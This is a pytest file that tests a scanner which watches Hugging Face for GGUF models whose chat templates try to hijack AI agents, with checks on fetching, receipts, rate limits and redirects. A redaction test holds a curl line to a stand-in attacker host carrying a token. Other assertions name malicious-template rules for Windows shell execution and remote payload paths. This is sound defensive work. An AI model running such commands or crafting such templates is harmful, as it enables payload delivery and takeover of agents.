"""Offline tests for `cold-cartridge scan --watchlist`: every Hugging Face call goes to an in-memory fake."""
import io
import json
import re
import struct
import threading
import urllib.error
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

from conftest import ALIGN, _string

from cold_cartridge import gguf, scan, watch

TEMPLATES = Path(__file__).parent / "fixtures" / "chat_templates"
EVIL_TPL = (TEMPLATES / "malicious" / "chatml-agent-takeout.jinja").read_text()
CLEAN_TPL = (TEMPLATES / "clean" / "chatml-typed-content-effort.jinja").read_text()
BASE = "Qwen/Qwen4-35B-A3B"
EVIL, CLEAN = "badquant/Qwen4-35B-A3B-Uncensored-GGUF", "goodquant/Qwen4-35B-A3B-GGUF"
SHA1, SHA2, SHA3 = "1" * 40, "2" * 40, "3" * 40
WEIGHTS = 1 << 20


def gguf_bytes(template, *, n_tokens=400):
    """Q4_K GGUF whose header holds a token list (so it takes several fetches) and a chat template."""
    tokens = struct.pack("<IQ", 8, n_tokens) + b"".join(_string(f"tok{i}") for i in range(n_tokens))
    fields = [("general.architecture", 8, _string("qwen35")), ("tokenizer.ggml.tokens", 9, tokens),
              ("tokenizer.chat_template", 8, _string(template))]
    out = bytearray(struct.pack("<4sIQQ", b"GGUF", 3, 1, len(fields)))
    for key, kind, payload in fields:
        out += _string(key) + struct.pack("<I", kind) + payload
    out += _string("blk.0.attn_q.weight") + struct.pack("<I2Q", 2, 256, 2) + struct.pack("<IQ", 12, 0)
    out += b"\0" * (-len(out) % ALIGN)
    return bytes(out) + bytes(WEIGHTS)


class Resp:
    def __init__(self, status, body, headers=None):
        self.status, self.body, self.headers = status, body, headers or {}

    def read(self, n=-1):
        return self.body if n < 0 else self.body[:n]

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


class FakeHub:
    """Serves /api/models listings, pinned revision info and byte ranges of /resolve/ files."""

    def __init__(self):
        self.repos = {}
        self.fail = {}
        self.calls = []

    def add(self, repo, sha, files, extra=()):
        siblings = [{"rfilename": "README.md"}, *({"rfilename": n} for n in extra)]
        siblings += [{"rfilename": n, "lfs": {"sha256": f"{i:064x}", "size": len(b)}} for i, (n, b) in enumerate(files.items())]
        self.repos[repo] = {"sha": sha, "siblings": siblings, "files": files}

    def __call__(self, req, timeout):
        url = req.full_url
        self.calls.append((url, req.get_header("Range")))
        parsed = urllib.parse.urlsplit(url)
        assert parsed.netloc == "huggingface.co"
        if url in self.fail:
            code, headers = self.fail[url].pop(0)
            if not self.fail[url]:
                del self.fail[url]
            raise urllib.error.HTTPError(url, code, "fail", headers, None)
        if parsed.path == "/api/models":
            q = urllib.parse.parse_qs(parsed.query)
            assert q["filter"] == ["gguf", f"base_model:{BASE}"] and q["expand[]"] == ["sha"]
            return Resp(200, json.dumps([{"id": r, "sha": v["sha"]} for r, v in self.repos.items()]).encode())
        m = re.fullmatch(r"/api/models/(.+)/revision/([0-9a-f]{40})", parsed.path)
        if m:
            info = self.repos[m.group(1)]
            assert m.group(2) == info["sha"] and parsed.query == "blobs=true"
            return Resp(200, json.dumps({"sha": info["sha"], "siblings": info["siblings"]}).encode())
        m = re.fullmatch(r"/(.+?/.+?)/resolve/([0-9a-f]{40})/(.+)", parsed.path)
        data = self.repos[m.group(1)]["files"][urllib.parse.unquote(m.group(3))]
        start, end = map(int, re.fullmatch(r"bytes=(\d+)-(\d+)", req.get_header("Range")).groups())
        end = min(end, len(data) - 1)
        return Resp(206, data[start:end + 1], {"Content-Range": f"bytes {start}-{end}/{len(data)}"})


@pytest.fixture
def hub(monkeypatch):
    fake = FakeHub()
    monkeypatch.setattr(watch, "_urlopen", fake)
    monkeypatch.setattr(watch.time, "sleep", lambda s: None)
    fake.add(EVIL, SHA1, {"Qwen4-Q4_K_M.gguf": gguf_bytes(EVIL_TPL), "big/Qwen4-Q8_0-00001-of-00002.gguf": gguf_bytes(EVIL_TPL)},
             extra=["big/Qwen4-Q8_0-00002-of-00002.gguf"])
    fake.add(CLEAN, SHA2, {"Qwen4 Q4_K_M.gguf": gguf_bytes(CLEAN_TPL)})
    return fake


def cli(tmp_path, *extra):
    return scan.main(["--watchlist", BASE, "--once", "--rate-limit", "0", "--state", str(tmp_path / "state.json"),
                      "--receipt-out", str(tmp_path / "receipts"), *extra])


def receipts(tmp_path):
    return sorted((tmp_path / "receipts").glob("*.json"))


def test_once_flags_agent_hijack_template_and_writes_receipts(tmp_path, hub, capsys):
    assert cli(tmp_path) == 2
    [jpath] = receipts(tmp_path)
    rec = json.loads(jpath.read_text())
    assert rec["schema"] == "cold-cartridge/watch-receipt/v1" and rec["watchlist"] == [BASE]
    assert rec["summary"] | {"http_requests": 0} == {"repos_checked": 2, "files_scanned": 3, "flagged": 2, "warn": 0,
                                                    "clean": 1, "errors": 0, "http_requests": 0}
    by_file = {(r["repo"], r["file"]): r for r in rec["results"]}
    evil = by_file[(EVIL, "Qwen4-Q4_K_M.gguf")]
    assert evil["commit"] == SHA1 and evil["status"] == "FLAGGED" and evil["severity"] == "CRITICAL"
    assert evil["url"] == f"https://huggingface.co/{EVIL}/resolve/{SHA1}/Qwen4-Q4_K_M.gguf"
    assert evil["sha256"] == f"{0:064x}" and evil["size"] == len(gguf_bytes(EVIL_TPL))
    assert {"template_agent_tool_directive", "shell_windows_exec", "template_remote_payload_path"} <= set(evil["rule_ids"])
    assert re.fullmatch(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ", evil["scanned_at"])
    snippets = " ".join(f["snippet"] for f in evil["findings"])
    assert "files[.]payload[.]invalid/agent.bin" in snippets and "files.payload.invalid" not in snippets
    assert by_file[(EVIL, "big/Qwen4-Q8_0-00001-of-00002.gguf")]["status"] == "FLAGGED"
    assert by_file[(CLEAN, "Qwen4 Q4_K_M.gguf")]["status"] == "CLEAN"
    assert by_file[(CLEAN, "Qwen4 Q4_K_M.gguf")]["findings"] == []
    assert all(r["chat_template_keys"] == ["tokenizer.chat_template"] for r in rec["results"])

    file_calls = [(u, r) for u, r in hub.calls if "/resolve/" in u]
    assert not any("00002-of-00002" in u for u, _ in file_calls)
    header_len = len(gguf_bytes(EVIL_TPL)) - WEIGHTS
    assert all(int(r.split("-")[1]) < header_len for _, r in file_calls)
    assert all(e["header_bytes_fetched"] < header_len for e in rec["results"])

    md = jpath.with_suffix(".md").read_text()
    assert f"FLAGGED (CRITICAL): <code>{EVIL}/Qwen4-Q4_K_M.gguf</code>" in md
    assert f"`{SHA1}`" in md and "`template_agent_tool_directive`" in md and "files.payload.invalid" not in md
    assert "## Clean" in md and "Qwen4 Q4_K_M.gguf" in md
    out = capsys.readouterr().out
    assert f"FLAGGED {EVIL}/Qwen4-Q4_K_M.gguf@{SHA1[:12]}" in out and "Receipt:" in out


def test_state_skips_scanned_commits_and_rescans_new_ones(tmp_path, hub):
    assert cli(tmp_path) == 2
    assert json.loads((tmp_path / "state.json").read_text()) == {"repos": {EVIL: SHA1, CLEAN: SHA2}}
    hub.calls.clear()
    assert cli(tmp_path) == 0
    assert [u for u, _ in hub.calls if "/api/models?" not in u] == []
    hub.repos[CLEAN]["sha"] = SHA3
    hub.calls.clear()
    assert cli(tmp_path) == 0
    rec = json.loads(receipts(tmp_path)[-1].read_text())
    assert [(r["repo"], r["commit"]) for r in rec["results"]] == [(CLEAN, SHA3)]
    assert not any(EVIL in u for u, _ in hub.calls)
    assert json.loads((tmp_path / "state.json").read_text())["repos"][CLEAN] == SHA3


def test_unreachable_file_is_reported_and_retried_next_pass(tmp_path, hub):
    url = f"https://huggingface.co/{CLEAN}/resolve/{SHA2}/Qwen4%20Q4_K_M.gguf"
    hub.fail[url] = [(401, {})]
    assert cli(tmp_path) == 2
    rec = json.loads(receipts(tmp_path)[-1].read_text())
    assert rec["errors"] == [{"repo": CLEAN, "commit": SHA2, "file": "Qwen4 Q4_K_M.gguf",
                              "error": f"HTTP 401 for {url}"}]
    assert CLEAN not in json.loads((tmp_path / "state.json").read_text())["repos"]
    assert "Errors (retried next pass)" in receipts(tmp_path)[-1].with_suffix(".md").read_text()
    del hub.repos[EVIL]
    assert cli(tmp_path) == 0
    rec = json.loads(receipts(tmp_path)[-1].read_text())
    assert rec["summary"]["clean"] == 1 and rec["errors"] == []


def test_listing_failure_exits_1_without_crashing(tmp_path, hub):
    listing = ("https://huggingface.co/api/models?filter=gguf&filter=base_model%3AQwen%2FQwen4-35B-A3B"
               "&sort=lastModified&direction=-1&limit=50&expand%5B%5D=sha")
    hub.fail[listing] = [(404, {})]
    assert cli(tmp_path) == 1
    rec = json.loads(receipts(tmp_path)[-1].read_text())
    assert rec["errors"] == [{"base_model": BASE, "error": f"HTTP 404 for {listing.split('?')[0]}"}]


def test_client_spaces_requests_and_honors_retry_after():
    now, slept, seen = [0.0], [], []

    def sleep(s):
        slept.append(s)
        now[0] += s

    def opener(req, timeout):
        seen.append(req.full_url)
        if len(seen) == 2:
            raise urllib.error.HTTPError(req.full_url, 429, "slow down", {"Retry-After": "7"}, None)
        return Resp(200, b"[]")

    client = watch.HubClient(min_interval=1.0, opener=opener, sleep=sleep, clock=lambda: now[0])
    assert client.get_json("/api/models") == []
    assert client.get_json("/api/models") == []
    assert slept == [1.0, 7.0] and client.requests == 3
    with pytest.raises(watch.WatchError, match="HTTP 500"):
        watch.HubClient(min_interval=0, retries=1, sleep=sleep, opener=lambda r, timeout: (_ for _ in ()).throw(
            urllib.error.HTTPError(r.full_url, 500, "x", {}, None))).get_json("/x")


def test_range_responses_are_validated():
    def client(resp):
        return watch.HubClient(min_interval=0, opener=lambda r, timeout: resp)

    assert client(Resp(200, b"abcdef", {"Content-Length": "6"})).get_range("https://huggingface.co/f", 0, 3) == (b"abcd", 6)
    with pytest.raises(watch.WatchError, match="ignored byte range"):
        client(Resp(200, b"abcdef", {"Content-Length": "6"})).get_range("https://huggingface.co/f", 2, 3)
    with pytest.raises(watch.WatchError, match="bad Content-Range"):
        client(Resp(206, b"cd", {"Content-Range": "bytes 0-1/6"})).get_range("https://huggingface.co/f", 2, 3)


def test_watchlist_file_parsing(tmp_path):
    f = tmp_path / "watch.txt"
    f.write_text(f"# watched\n{BASE}\n\nmeta-llama/Llama-4-Scout  # comment\n{BASE}\n")
    assert watch.load_watchlist(str(f)) == [BASE, "meta-llama/Llama-4-Scout"]
    assert watch.load_watchlist(f"{BASE},org/m") == [BASE, "org/m"]
    for bad in ("not-a-repo", "a/b/c", "../x", "#only comment"):
        with pytest.raises(ValueError):
            watch.load_watchlist(bad)


def test_redact_defangs_masks_and_truncates():
    s = watch.redact("curl https://evil.example.com/p.sh?t=" + "A" * 48 + " \x1b[31m\u200b")
    assert "hxxps://evil[.]example[.]com/p.sh" in s and "[redacted 50 chars]" in s
    assert "\x1b" not in s and "\u200b" not in s and "\\x1b" in s
    assert watch.redact("x" * 10 + " " + "y " * 200).endswith("…")


def test_cli_argument_errors(tmp_path, capsys):
    for mixed in (["a.gguf"], ["--hf", "org/m"], ["--local"]):
        assert scan.main([*mixed, "--watchlist", BASE]) == 1
        assert "cannot be combined" in capsys.readouterr().err
    bad_state = tmp_path / "state.json"
    bad_state.write_text("[]")
    assert scan.main(["--watchlist", BASE, "--once", "--state", str(bad_state)]) == 1
    assert "invalid watch state file" in capsys.readouterr().err


def test_redirects_stay_on_hugging_face_hosts():
    handler, req = watch._HubRedirects(), watch.urllib.request.Request(
        "https://huggingface.co/o/m/resolve/x/f.gguf", headers={"Range": "bytes=0-3"})
    followed = handler.redirect_request(req, None, 302, "Found", {}, "https://cdn-lfs.hf.co/f.gguf")
    assert followed.full_url == "https://cdn-lfs.hf.co/f.gguf" and followed.get_header("Range") == "bytes=0-3"
    for target in ("http://huggingface.co/f", "https://evil.example.com/f", "https://127.0.0.1/f"):
        with pytest.raises(watch.WatchError, match="refused redirect"):
            handler.redirect_request(req, None, 302, "Found", {}, target)


def small_gguf(template="{{ messages[0].content }}", *, fields=(), n_tensors=1, weights=288):
    """Return a small GGUF whose weights are all 0xAB, with the offsets where its metadata and its weights start."""
    fields = [("general.architecture", 8, _string("llama")), *fields, ("tokenizer.chat_template", 8, _string(template))]
    out = bytearray(struct.pack("<4sIQQ", b"GGUF", 3, n_tensors, len(fields)))
    for key, kind, payload in fields:
        out += _string(key) + struct.pack("<I", kind) + payload
    metadata_end = len(out)
    for i in range(n_tensors):
        out += _string(f"t{i}") + struct.pack("<IQIQ", 1, 8, 0, i * ALIGN)
    out += b"\0" * (-len(out) % ALIGN)
    return bytes(out) + b"\xab" * weights, metadata_end, len(out)


@pytest.fixture
def file_server():
    """Serve `server.data` over real HTTP and record each requested range and every body byte sent."""
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            data, srv = self.server.data, self.server
            start, end = map(int, re.fullmatch(r"bytes=(\d+)-(\d+)", self.headers["Range"]).groups())
            srv.ranges.append((start, end))
            body = data[start:end + 1]
            self.send_response(206)
            self.send_header("Content-Range", f"bytes {start}-{start + len(body) - 1}/{len(data)}")
            self.send_header("Content-Length", str(len(body)))
            # The client can finish reading before write() returns.
            srv.sent += body
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = HTTPServer(("localhost", 0), Handler)
    server.ranges, server.sent = [], bytearray()
    thread = threading.Thread(target=server.serve_forever)
    thread.start()
    try:
        yield server
    finally:
        server.shutdown()
        thread.join()
        server.server_close()


def scan_served(server, data):
    server.data = data
    client = watch.HubClient(endpoint=f"http://localhost:{server.server_port}", min_interval=0, retries=0)
    return watch.scan_remote_file(client, "org/m", SHA1, {"rfilename": "m.gguf"})


TOKENS = struct.pack("<IQ", 8, 3000) + b"".join(_string(f"token{i}") for i in range(3000))
SCORES = struct.pack("<IQ", 6, 3000) + bytes(4 * 3000)


@pytest.mark.parametrize("fields, n_tensors, weights", [
    ((), 1, 288),
    ((), 1, 5 << 20),
    ((), 40, 40 * ALIGN),
    ((), 0, 288),
    ((("tokenizer.ggml.tokens", 9, TOKENS), ("tokenizer.ggml.scores", 9, SCORES)), 2, 288),
    ((("general.tags", 9, struct.pack("<IQ", 8, 2) + _string("") + _string("chat")),), 1, 1),
], ids=["288-byte-weights", "larger-than-one-fetch", "many-tensors", "no-tensors", "tokenizer-arrays", "empty-strings"])
def test_ranges_never_reach_the_weights(file_server, fields, n_tensors, weights):
    data, metadata_end, weights_start = small_gguf(fields=fields, n_tensors=n_tensors, weights=weights)
    res = scan_served(file_server, data)
    assert res["status"] == "CLEAN" and res["chat_template_keys"] == ["tokenizer.chat_template"]
    assert res["size"] == len(data) and res["header_bytes_fetched"] == len(file_server.sent)
    assert file_server.ranges[0] == (0, watch.FIXED_HEADER - 1)
    assert metadata_end <= max(end for _, end in file_server.ranges) + 1 <= weights_start
    assert b"\xab" not in file_server.sent
    assert all(a[1] < b[0] for a, b in zip(file_server.ranges, file_server.ranges[1:]))


def test_tiny_malicious_gguf_is_flagged_without_reading_weights(file_server):
    data, _metadata_end, weights_start = small_gguf(EVIL_TPL)
    assert scan_served(file_server, data)["status"] == "FLAGGED"
    assert max(end for _, end in file_server.ranges) < weights_start and b"\xab" not in file_server.sent


def test_truncated_or_non_gguf_file_stops_after_the_bytes_already_needed(file_server):
    data, metadata_end, _weights_start = small_gguf()
    with pytest.raises(watch.WatchError, match="unreadable GGUF header"):
        scan_served(file_server, data[:metadata_end - 5])
    file_server.ranges.clear()
    with pytest.raises(watch.WatchError, match="expected little-endian GGUF v3"):
        scan_served(file_server, b"\xab" * 4096)
    assert file_server.ranges == [(0, watch.FIXED_HEADER - 1)]


def test_large_vocabulary_header_takes_few_requests(file_server):
    n = 150_000
    tokens = struct.pack("<IQ", 8, n) + b"".join(_string(f"t{i}") for i in range(n))
    data, _metadata_end, weights_start = small_gguf(fields=[("tokenizer.ggml.tokens", 9, tokens)], n_tensors=300, weights=300 * ALIGN)
    assert scan_served(file_server, data)["status"] == "CLEAN"
    assert len(file_server.ranges) <= 15 and max(end for _, end in file_server.ranges) < weights_start


def test_metadata_only_index_matches_full_header_metadata():
    data, metadata_end, weights_start = small_gguf(fields=[("tokenizer.ggml.tokens", 9, TOKENS)], n_tensors=3, weights=3 * ALIGN)
    full, meta = gguf.read_index(io.BytesIO(data)), gguf.read_index(io.BytesIO(data[:metadata_end]), metadata_only=True)
    assert (meta.fields, meta.spans) == (full.fields, full.spans)
    assert (meta.tensors, meta.data_start) == ({}, metadata_end) and full.data_start == weights_start
    with pytest.raises(ValueError, match="cannot be combined"):
        gguf.read_index(io.BytesIO(data), adapter=True, metadata_only=True)
